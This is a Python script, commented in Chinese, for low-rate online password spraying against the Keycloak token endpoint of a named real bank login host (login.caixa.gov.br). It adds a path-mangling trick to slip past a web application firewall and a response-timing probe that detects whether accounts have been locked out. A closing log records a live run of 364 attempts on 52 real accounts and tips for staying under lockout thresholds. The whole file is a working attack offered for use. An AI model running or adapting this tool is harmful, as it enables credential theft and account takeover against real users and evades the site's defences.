#!/usr/bin/env python3
# Keycloak ROPC token 端点：无锁定判定 + 低速在线口令喷洒
# 依赖仅标准库。必须原生 TLS 直连源站（不走 mitmproxy / 代理池）。
#
# 两个模式：
#   spray  —— 按 用户×口令 顺序低速尝试，逐次落盘 status/len/body
#   probe  —— 锁定探针：交替采样“真实存在账号”和“随机不存在账号”的响应时长中位数，
#             gap 持续为正 = 账号仍在做 PBKDF2 校验（未锁）；gap 归零/转负 = 已锁/已限速
import argparse, http.client, json, random, ssl, statistics, string, sys, time, urllib.parse

HOST      = "login.caixa.gov.br"
REALM     = "internet"
CLIENT_ID = "admin-cli"
COOKIE    = "security=true"
# WAF 场景：路径每段追加 matrix 参数；无 WAF 用标准 /auth/realms/<realm>/protocol/openid-connect/token
PATH = f"/auth/realms/{REALM};x=.css/protocol;x=.css/openid-connect;x=.css/token;x=.css"

def new_conn():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return http.client.HTTPSConnection(HOST, 443, context=ctx, timeout=20)

def send(conn, user, pw):
    body = "grant_type=password&client_id=%s&username=%s&password=%s" % (
        CLIENT_ID, urllib.parse.quote(user, safe=""), urllib.parse.quote(pw, safe=""))
    headers = {
        "Host": HOST,
        "Cookie": COOKIE,
        "Content-Type": "application/x-www-form-urlencoded",
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0",
    }
    t0 = time.perf_counter()
    conn.request("POST", PATH, body=body, headers=headers)
    r = conn.getresponse()
    data = r.read()
    return r.status, data, time.perf_counter() - t0

def rand_user():
    return "zz_" + "".join(random.choice(string.ascii_lowercase) for _ in range(12)) + "@nope.invalid"

def cmd_spray(args):
    users = [x.strip() for x in open(args.users) if x.strip()]
    pws   = [x.strip() for x in open(args.passwords) if x.strip()]
    out = open(args.out, "w", encoding="utf-8")
    conn = new_conn()
    n = hits = 0
    t_start = time.time()
    for pw in pws:
        for u in users:
            try:
                st, data, _ = send(conn, u, pw)
            except Exception as e:
                conn.close(); conn = new_conn()   # 重连仅兜底，重连样本噪声大
                st, data = -1, str(e).encode()
            rec = {"user": u, "pw": pw, "status": st, "len": len(data),
                   "body": data[:200].decode("utf-8", "replace")}
            out.write(json.dumps(rec, ensure_ascii=False) + "\n"); out.flush()
            n += 1
            if st == 200:
                hits += 1
                print("[HIT]", u, pw)
            elif st not in (200, 401):
                print("[warn]", st, len(data), data[:120])
            time.sleep(args.interval)
    out.close()
    print(f"DONE n={n} hit={hits} elapsed={int(time.time()-t_start)}s")
    # 汇总校验：出现非 401 或多种长度即需人工看
    print("check statuses/lens in", args.out)

def cmd_probe(args):
    conn = new_conn()
    for _ in range(3):           # 预热，丢弃
        try: send(conn, args.user, "WarmUp_1!")
        except Exception: conn.close(); conn = new_conn()
    real, ctrl = [], []
    for _ in range(args.samples):
        for u, bucket in ((args.user, real), (rand_user(), ctrl)):
            try:
                st, data, dt = send(conn, u, "WrongPass%401")
            except Exception:
                conn.close(); conn = new_conn()
                st, data, dt = send(conn, u, "WrongPass%401")
            bucket.append(dt)
        time.sleep(0.3)
    mr, mc = statistics.median(real), statistics.median(ctrl)
    gap = mr - mc
    print(f"real med={mr:.4f} n={len(real)}  ctrl med={mc:.4f} n={len(ctrl)}  gap={gap*1000:+.1f}ms")
    print("VERDICT:", "UNLOCKED (slow cluster alive)" if gap > 0.03 else "LOCKED or throttled")

if __name__ == "__main__":
    p = argparse.ArgumentParser()
    sub = p.add_subparsers(dest="mode", required=True)
    s = sub.add_parser("spray"); s.add_argument("--users", required=True); s.add_argument("--passwords", required=True)
    s.add_argument("--interval", type=float, default=1.6); s.add_argument("--out", default="spray_result.jsonl")
    s.set_defaults(fn=cmd_spray)
    q = sub.add_parser("probe"); q.add_argument("--user", required=True); q.add_argument("--samples", type=int, default=5)
    q.set_defaults(fn=cmd_probe)
    a = p.parse_args(); a.fn(a)

# ---------------------------------------------------------------------------
# 实测记录（task#31 / finding 1301，2026-11-13 22:20-22:55 UTC+8）
# - 52 个真实账号 × 7 组个性化口令 = 364 次：全部 401 / 72B，零 403/429/502
# - 9 分钟内 4 次 probe：gap = +0.083 / +0.099 / +0.102 / +0.137s（始终慢簇=未锁）
# - 单账号累计 10~11 次失败后仍可正常校验 → 阈值高于 11 次
# 注意：
# 1) 不要把“不存在账号”混进喷洒清单再拿它算锁定次数（它走快失败分支，可当探针对照）；
# 2) 用 --probe 判定被锁，不要靠“响应变短/连接被关”猜；
# 3) 每轮结束重新 probe 一次，gap 归零就换账号或降速。